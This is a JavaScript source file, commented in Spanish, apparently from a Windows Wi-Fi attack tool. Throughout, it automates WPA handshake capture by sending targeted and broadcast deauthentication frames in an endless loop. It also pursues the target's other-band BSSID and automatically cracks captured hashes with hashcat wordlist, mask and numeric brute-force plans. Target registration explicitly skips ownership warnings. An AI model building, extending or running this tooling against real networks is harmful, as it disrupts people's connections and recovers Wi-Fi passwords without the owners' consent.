  log('[aic] handshake 1 paso: ' + bssid + ' ' + freq + 'MHz ssid="' + ssid + '"' +
      (client ? ' client=' + client : ' client=(auto)') + ' · acepta el UAC…', 'warn');
  // Banda del BSSID elegido y, si el SSID es dual-band, el BSSID de la otra
  // banda (el cliente puede reasociarse alli tras el deauth y el 4-way se
  // escaparia de una captura en una sola banda).
  const band = freq >= 4900 ? '5 GHz' : '2.4 GHz';
  let altB = null, altF = 0, altC = 0;
  try {
    // Candidato de la otra banda: mismo SSID, mismo OUI y BSSID "vecino"
    // (los dual-band suelen diferir en 1-8 bits); así no se ataca otro router
    // que comparta SSID (p.ej. MOVISTAR_XXXX del vecino).
    const bitsDiffer = function (a, b) {
      let d = 0;
      for (let i = 0; i < 6; i++) {
        let x = (parseInt(a.substr(i * 3, 2), 16) || 0) ^ (parseInt(b.substr(i * 3, 2), 16) || 0);
        while (x) { d += x & 1; x >>= 1; }
      }
      return d;
    };
    const sibs = (typeof lastNets !== 'undefined' ? lastNets : []).filter(function (n) {
      const nb = String(n.bssid || '').toLowerCase();
      const nf = window.channelToFreqMhz(n.channel);
      if (!nb || nb === bssid) return false;
      if (String(n.ssid || '').trim() !== ssid) return false;
      if (!nf || Math.abs(nf - freq) < 200) return false;
      if (nb.slice(0, 8) !== bssid.slice(0, 8)) return false;      // mismo OUI
      return bitsDiffer(nb, bssid) <= 8;                           // mismo equipo
    }).sort(function (x, y) {
      return (parseInt(y.signal, 10) || -999) - (parseInt(x.signal, 10) || -999);
    });
    if (sibs.length) { altB = String(sibs[0].bssid).toLowerCase(); altF = window.channelToFreqMhz(sibs[0].channel); altC = parseInt(sibs[0].channel, 10) || 0; }
  } catch (e) { /* sin lista de escaneo: solo banda elegida */ }
  log('[aic] banda ' + band + ' (' + freq + ' MHz)' +
      (altB ? ' · doble banda: alternativa ' + altB + ' ' + altF + ' MHz (misma SSID)' : ' · sin BSSID en la otra banda'),
      'info');
  if (altB) {
    // D-19: la otra banda es OTRO BSSID; no heredar autorización sólo por SSID.
    if (!(await window.ensureAttackTargetAuthorized({
      bssid: altB, ssid, channel: altC, freq: altF, source: 'runAicHandshake/altBand',
    }))) return fail('Ataque bloqueado: BSSID alternativo sin valor válido');
  }
  if (window._aicBusy) {
    // P1: en vez de fallar al instante, ESPERAR a que la captura en curso
    // libere el device (el ataque manual y el cazador AIC compiten por la
    // unica radio). Con el cazador pausado por el ataque, esto resuelve la
    // contencion sin "ya hay una captura" en bucle.
    // Si quien ocupa es la medición automática (clientes/WPS), precancelarla.
    if (window._autoMeasuring) {
      log('[aic] medición automática en curso: se cancela para capturar ya…', 'warn');
      try { window.stopClientsScan(); } catch (e) { /* sin log duplicado */ }
    }
    log('[aic] otra captura AIC en curso; se espera a que termine (máx 120 s)…', 'warn');
    const waitUntil = Date.now() + 120000;
    while (window._aicBusy && !window._simpleStop && Date.now() < waitUntil) await new Promise((r) => setTimeout(r, 500));
    if (window._simpleStop) return fail('detenido por el usuario durante la espera');
    if (window._aicBusy) return fail('captura AIC en curso (timeout esperando a que se libere)');
  }
  window._aicBusy = true;
  try {
    window._aicPhase = 'captura'; // 1.0.111: latido del cazador por fase
    const r = await window.__invoke('aic_handshake', {
      bssid, freq, ssid, client: client || null,
      count: parseInt(o.count, 10) || 8,
      scanSecs: parseInt(o.scanSecs, 10) || 8,
      observeSecs: parseInt(o.observeSecs, 10) || 12,
      altBssid: altB, altFreq: altF || null,
      forceFresh: !!o.forceFresh,
    });
    const msg = (r && r.message) || 'sin mensaje';
    log('[aic] ' + msg, r && r.success ? 'ok' : 'warn');
    if (r && r.hash22000) log('[aic] .22000: ' + r.hash22000, 'info');
    // Solo .cracked OK si el backend lo confirma (success): la ruta .cracked
    // existe aunque hashcat falle (p.ej. sin backend OpenCL) y quede vacia.
    if (r && r.success && r.cracked) log('[aic] .cracked: ' + r.cracked, 'ok');
    // E0-33: el backend ya NO lanza un rockyou suelto. Si hay material real,
    // el crack lo hace el plan dirigido (keygens → wordlists/reglas → máscaras,
    // saltando etapas ya agotadas para este AP).
    if (!window._aicCancelRequested && r && r.crack_delegated && r.hash22000 && (r.hash_count || 0) > 0) {
      log('[aic] crack delegado al plan dirigido sobre ' + r.hash22000, 'info');
      // La captura ya terminó: liberar el candado AIC para que otra captura no
      // espere 120 s mientras corre el plan (CPU/GPU, no radio).
      window._aicBusy = false;
      try {
        window._aicPhase = 'crack';
        const pc = await window.autoCrackHandshake(r.hash22000, ssid, bssid);
        // 1.0.108: el plan ya corrió en este ataque (anti-doble-plan en la
        // etapa 5 de simpleAttack); `pc=null` = no corrió (M-13/guarda).
        r.crack_attempted = !!pc;
        // 1.0.105: propagar el éxito del auto-crack. El backend devuelve
        // `cracked=""` (no crackea), así que sin esto simpleAttack creía que
        // faltaba crackear y relanzaba el plan (doble plan medido 23:17).
        if (pc && pc.success && !r.cracked) {
          r.cracked = r.hash22000 + '.cracked';
          log('[aic] crack automático confirmó la clave; marcado cracked (simpleAttack no relanza el plan).', 'ok');
        } else if (pc && pc.timeout) {
          // 1.0.107: el auto-crack ya quemó 5 min y se cortó (con drenaje):
          // la etapa 5 NO debe relanzar el mismo plan en este ataque.
          r.crack_timed_out = true;
          log('[aic] auto-crack cortado por timeout (5 min); la etapa 5 no relanzará el plan en este ataque.', 'warn');
        }
      } catch (e) { log('[aic] plan de crack: ' + e, 'warn'); }
    }
    return r || fail('sin respuesta del backend');
  } catch (e) {
    log('[aic] handshake: ' + e, 'error');
    return fail(String(e));
  } finally {
    window._aicBusy = false;
    window._aicPhase = '';
    window._aicLastCaptureEnd = Date.now(); // para que doScan espere la re-enumeracion
  }
};

// Prepara el RT3070 para TX raw (netr28ux → WinUSB) con UAC. No toca la
// alimentación ni hace kick FIRMWARE(8). Éxito REAL = `usb_raw_status` posterior.
window.prepareTx = async function () {
  if (window._usbPrepareRunning) return false;
  if (window._usbPrepareAttempted) {
    log('[usb-tx] Ya se intentó preparar TX en esta sesión; no se repite (recarga la app para reintentar).', 'warn');
    return false;
  }
  window._usbPrepareAttempted = true;
  window._usbPrepareRunning = true;
  try {
    log('[usb-tx] Preparando TX: netr28ux → WinUSB (saldrá UAC). El monitor/captura sigue en RT73.', 'warn');
    const r = await window.__invoke('usb_raw_prepare');
    log('[usb-tx] ' + ((r && r.message) || 'sin respuesta'), r && r.success ? 'warn' : 'error');
    if (!(r && r.success)) return false;
    const tries = parseInt(30) || 30;
    for (let i = 0; i < tries; i++) {
      await new Promise(res => setTimeout(res, 1500));
      const st = await window.__invoke('usb_raw_status').catch(() => ({ success: false }));
      if (st && st.success) {
        window._usbAlive = true;
        log('[usb-tx] ✅ RT3070 accesible por WinUSB: TX listo.', 'ok');
        if (typeof renderHero === 'function') renderHero();
        return true;
      }
    }
    log('[usb-tx] Aún no accesible por WinUSB. Acepta el UAC / revisa C:\\Users\\Public\\uifipill_winusb_prepare.log', 'error');
    return false;
  } catch (e) {
    log('[usb-tx] ' + e, 'error');
    return false;
  } finally {
    window._usbPrepareRunning = false;
  }
};

function hunterStatus(txt) {
  const el = $('hunter-status');
  if (el) el.textContent = txt;
}
function saveHunterTarget(bssid, ssid, channel) {
  try { localStorage.setItem(HUNTER_KEY, JSON.stringify({ bssid, ssid, channel })); } catch {}
}
function clearScheduledResume() {
  if (window._hunterResumeTimer !== null && window._hunterResumeTimer !== undefined) {
    clearTimeout(window._hunterResumeTimer);
    window._hunterResumeTimer = null;
  }
  window._hunterResumeGen = (window._hunterResumeGen || 0) + 1; // invalida cadenas pendientes
}
function hunterStopBlocked() {
  return !!(window._simpleStop || window._hunterStopRequested || window._aicHuntStopRequested || window._aicCancelRequested);
}
function stopHunter(reason, silent, keepAic) {
  // F3 cont.88: limpiar pausas y reanudaciones incluso si no había cazador activo.
  clearScheduledResume();
  window._hunterPaused = false;
  window._hunterPausedAic = false;
  window._aicHuntPausedAic = false;
  if (!window._hunterActive && !window._hunterRunning) {
    // no tocar el cazador Npcap, pero igual parar el bucle AIC si estaba
    if (!keepAic && window._aicHuntActive) { try { window.stopAicHunter(); } catch (e) {} }
    return;
  }
  window._hunterActive = false;
  window._hunterPaused = false;
  window._hunterStopRequested = true; // aborta también la ráfaga en curso
  window._hunterGen = (window._hunterGen || 0) + 1; // invalida el ciclo en vuelo
  if (window._hunterTimer) { clearTimeout(window._hunterTimer); window._hunterTimer = null; }
  hunterStatus('');
  // Modo automatico AIC: detener el bucle SALVO cuando el cazador Npcap se
  // apaga solo porque no hay monitor (keepAic) o al ir a arrancar el AIC.
  if (!keepAic) { try { window.stopAicHunter(); } catch (e) {} }
  if (!silent) log('[cazador] detenido' + (reason ? ' (' + reason + ')' : '') + '.', 'warn');
}
window.stopAicHunter = function () {
  // Detener debe impedir NUEVOS ciclos/reintentos. No se puede matar un
  // `aic_fw.exe` elevado ya lanzado desde aqui sin protocolo de cancelacion
  // real del backend; no se limpia `_aicBusy` a mano para no simular que el
  // device ya se libero. `aic_lock` + `finally` restaura vendor en el script.
  clearScheduledResume();
  window._aicCancelRequested = true;
  window._aicHuntStopRequested = true;
  window._aicHuntActive = false;
  window._aicHuntPausedAic = false;
  window._hunterPaused = false;       // F3 cont.88
  window._hunterPausedAic = false;    // F3 cont.88
};
// Pausa temporal mientras hay un ataque manual: NO es un "Detener" del usuario.
function pauseHunterForAttack() {
  if (window._hunterPaused) return; // una sola pausa aunque se llame dos veces
  const hadNpcap = window._hunterActive || window._hunterRunning;
  const hadAic = window._aicHuntActive;
  if (!hadNpcap && !hadAic) return;
  window._hunterActive = false;
  window._hunterStopRequested = true;
  window._hunterGen = (window._hunterGen || 0) + 1; // el ciclo en vuelo no debe seguir TX
  if (window._hunterTimer) { clearTimeout(window._hunterTimer); window._hunterTimer = null; }
  // P1: pausar TAMBIEN el cazador AIC (si no, compite por la unica radio AIC y
  // el ataque manual se atasca esperando _aicBusy). Se reanuda al terminar.
  window._hunterPausedAic = hadAic;
  if (hadAic) window._aicHuntStopRequested = true;
  window._hunterPaused = true;
  hunterStatus('⏸ pausado por ataque');
  log('[cazador] PAUSADO durante el ataque' + (hadAic ? ' (incluye cazador AIC)' : '') + '; se reanudará al terminar.', 'info');
}
function resumeHunterIfPaused() {
  if (!window._hunterPaused) return;
  clearScheduledResume();
  const resumeToken = window._hunterResumeGen;
  const stopped = () => resumeToken !== window._hunterResumeGen || !!(
    window._simpleStop || window._hunterStopRequested || window._aicHuntStopRequested || window._aicCancelRequested
  ); // F3 cont.88
  const scheduleResume = (startFn, delayMs) => {
    if (window._hunterResumeTimer !== null && window._hunterResumeTimer !== undefined) clearTimeout(window._hunterResumeTimer);
    window._hunterResumeTimer = setTimeout(() => {
      window._hunterResumeTimer = null;
      if (stopped()) return;
      if (_attackBusy) { scheduleResume(startFn, 3000); return; } // F4 cont.88: otro ataque; no perder pausa
      startFn();
    }, delayMs);
  };
  const wasAic = window._hunterPausedAic;
  if (wasAic) {
    const t = window._aicHuntTarget;
    if (!t || !t.bssid || !window._autoHunt) { window._hunterPaused = false; window._hunterPausedAic = false; return; }
    // `pauseHunterForAttack` puso stop-requested; esto es pausa temporal, no Detener.
    window._aicHuntStopRequested = false;
    window._aicCancelRequested = false;
    // Si la radio se ocupó entre el fin del ataque y este reanude (p. ej. la
    // medición automática), reintentar en vez de perder el cazador (cont. 83),
    // pero SOLO mientras no se pida Detener (F3 cont.88).
    let tries = 0;
    const tryResume = () => {
      if (stopped()) return; // incluye cancelado/reprogramado + Detener
      if (window._aicHuntActive) return; // ya reanudado por otra vía
      if (window._aicBusy && tries < 40) { tries++; scheduleResume(tryResume, 3000); return; }
      window._hunterPaused = false;
      window._hunterPausedAic = false;
      log('[cazador-aic] reanudando tras el ataque contra ' + t.bssid + '…', 'info');
      scheduleResume(() => {
        if (stopped() || window._aicHuntActive) return;
        window.startAicHunter(t.bssid, t.ssid, t.channel);
      }, 1200);
    };
    tryResume(); return;
  }
  window._hunterPaused = false;
  window._hunterPausedAic = false;
  const t = window._hunterTarget;
  if (!t || !t.bssid) return;
  // Npcap pausado por ataque: `_hunterStopRequested` no es Detener del usuario.
  window._hunterStopRequested = false;
  log('[cazador] reanudando tras el ataque contra ' + t.bssid + '…', 'info');
  scheduleResume(() => startHunter(t.bssid, t.ssid, t.channel), 1200);
}
// E0-29 (decisión del usuario): tras capturar un handshake se lanza SOLO el
// plan de crack acotado (M-10: wordlists/reglas + máscaras ≤10^8), sin
// confirmación modal. Se registra todo en la consola y Detener lo corta.
window._autoCrackTried = window._autoCrackTried || new Set();
async function autoCrackHandshake(hashFile, ssid, bssid) {
  if (!hashFile) return null;
  // M-13: un handshake NUEVO del MISMO AP tiene la misma contraseña (solo
  // cambian los nonces). Repetir el plan cada captura gastaba 5 min de GPU
  // una y otra vez sin nueva información.
  const key = String(bssid || '').toUpperCase();
  if (key && window._autoCrackTried.has(key)) {
    log('[auto-crack] ' + key + ' ya analizado en esta sesión: mismo AP, misma clave. Se sigue cazando.', 'info');
    return null;
  }
  if (key) window._autoCrackTried.add(key);
  // 1.0.108 (M-13): la marca actúa de guarda en vuelo; si el plan NO
  // completa (timeout/detenido/error) se retira para poder reintentar en
  // esta sesión (antes quedaba «analizado» para siempre tras un corte).
  const unmarkTried = () => { if (key) window._autoCrackTried.delete(key); };
  // 1.0.105: si esto corre DENTRO de simpleAttack, la orquestación sigue viva
  // tras el crack (etapa 5 + finally): no soltar su lock ni reanudar cazador aquí.
  const orchestrating = !!window._simpleOrchestrating;
  log('[auto-crack] plan acotado sobre ' + hashFile, 'info');
  currentAttackId = 'crack_plan';
  if (!orchestrating) {
    setAttackRunning(true, 'Auto-crack (plan acotado)…');
    armAttackWatchdog();
  }
  try {
    // Registrar la espera ANTES de invocar (1.0.105): un plan sobre material
    // ya crackeado completa en milisegundos y emitía `attack-completed`
    // antes de que existiera el waiter → espera colgada sin timeout.
    const doneP = waitForAttack('crack_plan', 5 * 60 * 1000);
    const r = await window.__invoke('crack_plan_run_bg', {
      hashFile, ssid: ssid || '', bssid: bssid || '', externalGenerator: null,
      bounded: true, // 1.0.112: cap por etapa (best64 ya no se come los 5 min)
    });
    // Techo de 5 min por handshake: una pasada masiva no puede quedarse
    // horas en un solo AP. Si se agota, se cancela el plan de verdad.
    const done = await doneP;
    if (done && done.detenido) {
      unmarkTried();
      log('[auto-crack] plan detenido por el usuario (no queda marcado como analizado: podrás reintentarlo).', 'warn');
      return { success: false, detenido: true };
    }
    if (done && done.timeout) {
      // 1.0.107 drenaje: registrar la espera de la completion del plan
      // cancelado ANTES de cancelar y aguardarla (acotada). Sin esto, esa
      // completion tardía resolvía el waiter de un segundo plan en la
      // etapa 5 (mismo id `crack_plan`) y la UI se desbloqueaba con el
      // plan #2 huérfano. La marca timeout impide además el relanzado.
      const drainedP = waitForAttack('crack_plan', 60000);
      try { await window.__invoke('crack_plan_cancel'); } catch (e) {}
      const drained = await drainedP;
      unmarkTried(); // 1.0.108: el timeout no prueba que el AP esté analizado
      log('[auto-crack] plan cortado tras 5 min (límite de la pasada automática).'
        + (drained && !drained.timeout ? ' Terminación confirmada; no se relanza en este ataque.' : ' Sin confirmación de terminación en 60 s.'), 'warn');
      return { success: false, timeout: true };
    }
    const p = (done && done.p) || {};
    if (p.success) {
      const m = String(p.stdout || '').match(/CRACKED:\s*([^\r\n]+)/);
      log('[auto-crack] ✅ CONTRASEÑA ENCONTRADA: ' + (m ? m[1].trim() : 'ver .cracked'), 'ok');
    } else {
      // E0-33: veredicto honesto con lo que el plan REALMENTE hizo.
      const out = String((p && p.stdout) || '');
      const skips = (out.match(/^\[plan\] SKIP /gm) || []).length;
      const probed = (out.match(/^\[plan\] -- /gm) || []).length;
      log('[auto-crack] plan terminado sin clave · ' + ((r && r.stages) || 0) + ' etapas: ' +
          probed + ' probadas, ' + skips + ' omitidas (ya agotadas para este AP u otro motivo).', 'warn');
      if (skips) {
        // 1.0.108: detalle visible de QUÉ se saltó y cuándo (el backend ya
        // incluye la fecha del ledger en cada línea SKIP).
        out.split('\n').filter(l => /^\[plan\] SKIP /.test(l)).slice(0, 3)
          .forEach(l => log('[auto-crack] ' + l.trim(), 'info'));
        log('[auto-crack] window.crackLedgerClear() borra el registro de etapas agotadas si el material cambió.', 'info');
      }
    }
    return p;
  } catch (e) { unmarkTried(); log('[auto-crack] ' + e, 'error'); return null; }
  finally {
    // 1.0.105: con orquestación viva manda su finally (etapa 5/lock/cazador);
    // soltar aquí el lock dejaba la UI desbloqueada y sin watchdog a media
    // ejecución (medido 2026-12-10 23:17).
    if (!orchestrating) {
      if (currentAttackId === 'crack_plan') currentAttackId = null;
      setAttackRunning(false);
      // M-12: reanudar la caza dirigida tras analizar el material. Si el usuario
      // pulsó Detener durante el crack, stopHunter ya dejó _hunterPaused=false
      // y aquí NO se reanuda nada.
      resumeHunterIfPaused();
    }
  }
}

window.autoCrackHandshake = autoCrackHandshake; // accesible desde la consola/diagnóstico

// E0-33: borra el registro persistente de etapas agotadas por AP
// (%LOCALAPPDATA%\UIFIPILL\crack_ledger.json). Se usa cuando el material
// mejora de verdad (wordlist nueva con otro nombre, regla distinta) o para
// reintentar a mano lo ya agotado.
window.crackLedgerClear = async function () {
  try {
    const r = await window.__invoke('crack_ledger_clear');
    log('[crack-ledger] ' + ((r && (r.output || r.stderr)) || 'sin respuesta'), r && r.success ? 'ok' : 'warn');
    return !!(r && r.success);
  } catch (e) {
    log('[crack-ledger] ' + e, 'error');
    return false;
  }
};

// E0-34 (C1): fuerza bruta numérica por tandas con control térmico.
// Antes vivía en un script suelto de %TEMP% (fuera del repo). Ahora es comando
// backend + botones reales: guarda el avance, enfría la GPU y anota el final
// en el registro E0-33 para no repetirlo en este AP.
window.useCrackHashForBruta = function () {
  const src = valOrEmpty(($('crackx-hash') || {}).value)
    || valOrEmpty(($('crack-hash') || {}).value)
    || valOrEmpty(($('ultra-hash') || {}).value);
  if (!src) { log('[bruta] no hay hash en el crackeador: escríbelo a mano.', 'warn'); return; }
  $('bruta-hash').value = src;
  log('[bruta] hash heredado: ' + src, 'info');
};

window.runBruteforceDigits = async function () {
  const hashFile = valOrEmpty($('bruta-hash').value);
  const digits = parseInt(($('bruta-digits') || {}).value, 10) || 0;
  const hint = $('bruta-hint');
  if (!hashFile) { log('[bruta] falta el .22000', 'warn'); if (hint) hint.textContent = 'Falta el .22000.'; return false; }
  if (!(digits >= 8 && digits <= 12)) { log('[bruta] dígitos fuera de 8..12 (una clave WPA tiene ≥8 caracteres)', 'warn'); if (hint) hint.textContent = 'Dígitos: entre 8 y 12.'; return false; }
  // Veredicto previo honesto: 490 kH/s es la tasa MEDIDA de esta GPU en -m 22000.
  const keyspace = Math.pow(10, digits);
  const horas = keyspace / 490000 / 3600;
  const bssid = valOrEmpty(($('ultra-bssid') || {}).value) || valOrEmpty(($('attack-bssid') || {}).value) || '';
  const ssid = (window._profile && window._profile.ssid) || valOrEmpty(($('ultra-ssid') || {}).value) || '';
  if (hint) hint.textContent = `?d×${digits}: ${keyspace.toLocaleString()} candidatas ≈ ${horas < 1 ? Math.round(horas * 60) + ' min' : horas.toFixed(1) + ' h'} de GPU pura (por tandas, con enfriamientos).`;
  if (!claimAttack('crack_bruteforce')) return false;
  showProgress(true);
  setAttackRunning(true, `Fuerza bruta ?d×${digits} por tandas.`);
  try {
    const r = await window.__invoke('crack_bruteforce_digits', { hashFile, digits, bssid: bssid || null, ssid: ssid || null });
    // El backend no relanza un espacio ya agotado para este AP (registro E0-33).
    if (r && r.already_exhausted) {
      log('[bruta] ' + (r.message || 'ya agotado'), 'warn');
      if (hint) hint.textContent = r.message || 'Ya agotado para este AP.';
      if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
      setAttackRunning(false);
      showProgress(false);
      return false;
    }
    // Ya había un `.cracked` antes de empezar: nada que hacer.
    if (r && r.already_cracked) {
      log('[bruta] ya crackeado antes: ' + (r.cracked || ''), 'ok');
      if (hint) hint.textContent = 'Ya crackeado: ' + (r.cracked || '');
      if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
      setAttackRunning(false);
      showProgress(false);
      return true;
    }
    log(`[bruta] lanzada: ${r.chunks_total} tanda(s) de ${r.chunk_keyspace.toLocaleString()}; empieza en la ${r.start_chunk + 1}.`, 'info');
    return true;
  } catch (e) {
    log(`[bruta] ERROR al iniciar: ${e}`, 'error');
    if (hint) hint.textContent = 'Error: ' + e;
    if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
    setAttackRunning(false);
    showProgress(false);
    return false;
  }
};

window.cancelBruteforceDigits = async function () {
  try { await window.__invoke('crack_bruteforce_cancel'); } catch (e) { log('[bruta] ' + e, 'warn'); }
  return window.cancelCurrentAttack();
};

listen('attack-completed', (event) => {
  try {
    const d = event.payload || event || {};
    if (d.id === 'crack_bruteforce') {
      const hint = $('bruta-hint');
      if (hint) hint.textContent = d.stdout || (d.success ? 'Clave encontrada' : 'Sin resultado');
      log('[bruta] ' + (d.stdout || 'terminado.'), d.success ? 'ok' : 'warn');
    }
  } catch {}
});

// Salida directa de Linux (iw/wash/airodump/reaver): el backend la emite
// línea a línea mientras la ejecuta; la consola la muestra en vivo.
listen('linux-output', (ev) => {
  try {
    const p = (ev && ev.payload) || {};
    const line = String(p.line || '');
    if (!line) return;
    const isErr = p.stream === 'stderr';
    log(`[linux${isErr ? ' err' : ''}] ${line}`, isErr ? 'warn' : 'linux');
  } catch (e) { /* la consola nunca debe romper el streaming */ }
});

function startHunter(bssid, ssid, channel) {
  if (!bssid) { log('[cazador] sin objetivo: no arranca.', 'warn'); return; }
  if (window._aicHuntActive) return; // el cazador AIC en bucle ya esta activo
  if (hunterStopBlocked()) { log('[cazador] no reanudar tras Detener.', 'info'); return; } // F3 cont.88
  if (attackIsBusy() || window._simpleOrchestrating) {
    log('[cazador] no arranca: hay un ataque en curso (evitando TX solapado).', 'warn');
    return;
  }
  // D-19: no se inicia TX por selección; el objetivo se registra (SSID+BSSID+
  // banda+canal) sin avisos de propiedad y se exige BSSID válido.
  Promise.resolve(window.ensureAttackTargetAuthorized({
    bssid, ssid: ssid || '', channel: parseInt(channel) || 0, source: 'cazador',
  })).then((authorized) => {
    if (!authorized) return;
    if (window._aicHuntActive) return;
    if (hunterStopBlocked()) return; // F3 cont.88
    if (attackIsBusy() || window._simpleOrchestrating) {
      log('[cazador] no arranca tras registrar el objetivo: hay un ataque en curso.', 'warn');
      return;
    }
    startHunterAuthorized(bssid, ssid, channel);
  }).catch((e) => log('[safety] error al registrar el objetivo: ' + e, 'error'));
}
function startHunterAuthorized(bssid, ssid, channel) {
  stopHunter('', true); // silencioso: el motivo ya lo loguea quien llama
  window._hunterActive = true;
  window._hunterStopRequested = false;
  window._hunterRunning = false;
  window._hunterCycle = 0;
  window._hunterMissCycles = 0;
  window._hunterTarget = { bssid, ssid: ssid || '', channel: parseInt(channel) || 0 };
  window._hunterStats = { passes: 0, frames: 0, packets: 0, eapol: 0 };
  window._simpleStop = false;
  saveHunterTarget(bssid, ssid, channel);
  hunterStatus('🐺 cazando…');
  log('[cazador] ACTIVO contra ' + bssid + (channel ? ' CH' + channel : '') + ' — deauth + captura en bucle; para con «Detener» o al capturar EAPOL.', 'warn');
  const gen = ++window._hunterGen;
  hunterCycle(gen);
}
async function hunterCycle(gen) {
  if (!window._hunterActive || window._hunterRunning || !window._hunterTarget) return;
  if (gen == null) gen = window._hunterGen;
  if (gen !== window._hunterGen) return;
  window._hunterRunning = true;
  const t = window._hunterTarget;
  const cy = ++window._hunterCycle;
  const stale = () => gen !== window._hunterGen || !window._hunterActive;
  try {
    // E0-30: NUNCA fabricar un cliente con clave falsa (su M2 lleva el MIC
    // de esa clave inventada y jamás sirve para la clave real). Primero
    // detectamos STAs reales asociadas al BSSID.
    const rep = await window.__invoke('detect_adapters');
    if (stale()) return;
    const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
    const ad = roles.monitor;
    if (!ad) {
      // NO caer a list[0]: con solo un AIC8800 (managed) el cazador
      // reintentaba cada 15 s contra una radio sin RX en monitor.
      const any = roles.any;
      const aic = window.uifipillIsAic(any);
      // `[cazador] DETENIDO` = el cazador NPCAP no tiene radio; NO para el AIC.
      log('[cazador] cazador Npcap sin radio' + (window._aicHuntActive ? '; el cazador AIC sigue' : '') +
          ' (' + (roles.monitorReason || 'sin adaptador con modo monitor') + ').', 'info');
      // keepAic=true: parar solo Npcap, NO matar el bucle `[cazador-aic]`.
      stopHunter('sin radio de captura', true, true);
      if (aic && t.ssid && window.channelToFreqMhz(t.channel)) {
        // Única vía medida con AIC sola (2026-12-03): 1 paso por WinUSB.
        hunterStatus('🤝 AIC handshake 1 paso');
        if (window._autoHunt) { window.startAicHunter(t.bssid, t.ssid, t.channel); return; }
        const r = await window.runAicHandshake({ bssid: t.bssid, ssid: t.ssid, channel: t.channel });
        if (r && r.success) log('[cazador] AIC handshake OK' + (r.cracked ? ' · .cracked: ' + r.cracked : ''), 'ok');
        return;
      }
      if (aic) {
        log('[cazador] El AIC8800D80 no entrega RX en monitor (medido). Pulsa Atacar para el handshake ' +
            '1 paso (necesita SSID y canal) o conecta un RT73 para capturar.', 'warn');
      }
      hunterStatus(aic ? '⚠ usa AIC 1 paso' : '⚠ sin radio de captura');
      return;
    }
    if (roles.txManaged && ad.guid === roles.txManaged.guid) {
      // Una sola radio: el RT3070 no puede ser monitor (Npcap) y TX (WinUSB) a
      // la vez. Sin una segunda radio no hay captura + inyección simultáneas.
      throw new Error('el RT3070 es la única radio monitor: añade una segunda radio (RT73) para capturar mientras el RT3070 inyecta');
    }
    const am = await window.__invoke('activate_monitor', { ifaceGuid: ad.guid, channel: t.channel || null });
    if (stale()) return;
    if (!(am && am.success)) {
      log('[cazador] DETENIDO: no se pudo activar monitor en ' + (ad.chipset || ad.name || ad.guid) +
          ': ' + ((am && am.message) || 'sin respuesta'), 'error');
      hunterStatus('⚠ monitor no activa');
      stopHunter('monitor no activa');
      return;
    }
    if (t.channel >= 1) {
      const sc = await window.__invoke('set_monitor_channel', { ifaceGuid: ad.guid, channel: t.channel });
      if (stale()) return;
      if (!(sc && sc.success)) {
        log('[cazador] DETENIDO: el driver rechaza el canal ' + t.channel + ': ' +
            ((sc && sc.message) || 'sin confirmación') + '. Sin canal no hay EAPOL posible.', 'error');
        hunterStatus('⚠ driver no cambia canal');
        stopHunter('driver no cambia canal');
        return;
      }
    }
    // Verificación real del canal por beacons (el readback OID es cacheado).
    const vr = window.channelVerify(await window.__invoke('verify_channel_rf', { guid: ad.guid, secs: 3, bssid: t.bssid }));
    if (stale()) return;
    log('[cazador] verify_channel_rf: ' + vr.message, 'info');
    if (!vr.success) {
      log('[cazador] DETENIDO: no se pudo verificar RX: ' + vr.message, 'error');
      hunterStatus('⚠ RX no verificable');
      stopHunter('RX no verificable');
      return;
    }
    if (!vr.rx_alive) {
      // 0 tramas NO es "el AP está en otro canal": en un entorno con redes
      // cercanas un monitor sano ve decenas de beacons en 3 s. Es RX muerto.
      log('[cazador] DETENIDO: el monitor entrega 0 tramas (' + (ad.chipset || ad.name || ad.guid) +
          '). No es un canal equivocado: no hay RX 802.11. Conecta un RT73 o pulsa Atacar para la vía AIC (1 paso).', 'error');
      hunterStatus('⚠ monitor RX 0 tramas');
      stopHunter('monitor sin RX');
      return;
    }
    if (vr.target_hits > 0) {
      window._hunterMissCycles = 0;
    } else {
      window._hunterMissCycles = (window._hunterMissCycles || 0) + 1;
      if (window._hunterMissCycles >= MAX_CHANNEL_MISS_CYCLES) {
        log('[cazador] DETENIDO: ' + window._hunterMissCycles + ' ciclos sin beacons del objetivo en CH' +
            t.channel + ' (RX vivo: ' + vr.packets + ' tramas, dominante CH' + vr.dominant +
            '). El AP puede estar en 5 GHz o en otro canal.', 'error');
        hunterStatus('⚠ objetivo no visible');
        stopHunter('objetivo no visible');
        return;
      }
      log('[cazador] sin beacons del objetivo en CH' + t.channel + ' (RX vivo: ' + vr.packets +
          ' tramas, dominante CH' + vr.dominant + ') — reintentando (' +
          window._hunterMissCycles + '/' + MAX_CHANNEL_MISS_CYCLES + ').', 'warn');
      return;
    }
    const cs = await window.__invoke('detect_clients', { ifaceGuid: ad.guid, bssid: t.bssid, durationSecs: 30 });
    if (stale()) return;
    const knownBssids = new Set((lastNets || []).map(n => String(n.bssid || '').toUpperCase()));
    const clients = ((cs && cs.clients) || [])
      .map(m => String(m).toUpperCase())
      .filter(m => /^([0-9A-F]{2}:){5}[0-9A-F]{2}$/.test(m) && !knownBssids.has(m));
    let broadcast = clients.length > 0 && (cy % 2 === 0);
    if (!clients.length) {
      // E0-30: no fabricar un cliente con clave falsa. Pero un STA idle (sin
      // tramas Data en 30 s) es invisible para detect_clients: parar aquí
      // (como antes, a los 3 ciclos) significaba NUNCA emitir el broadcast
      // deauth que fuerza su reconexión → nunca llegaba M1/M2.
      // P4 (2026-11-26): aunque no haya clientes detectados, igual emitimos
      // deauth BROADCAST para forzar la reconexión de los STAs idle/asociados.
      // P4-MEJORA (2026-11-26): límite máximo de cycles sin clientes para no
      // quedarse patrolando indefinitely en un objetivo sin STAs asociables.
      window._hunterNoClientCycles = (window._hunterNoClientCycles || 0) + 1;
      if (window._hunterNoClientCycles >= MAX_NO_CLIENT_CYCLES) {
        // Objetivo concluido: demasiados cycles sin STAs detectados.
        // Auto-caza (decisión usuario 2026-11-27): NO detenerse. Seguir
        // intentando desautenticar en bucle hasta capturar EAPOL o «Detener».
        // El límite solo se usa para informar, no para parar la caza.
        log('[cazador] ' + ((cs && cs.message) || 'sin clientes reales') +
            ' — ' + window._hunterNoClientCycles + ' cycles seguidos sin STAs. ' +
            'Auto-caza: SIGUE intentando deauth (solo para con «Detener»).', 'warn');
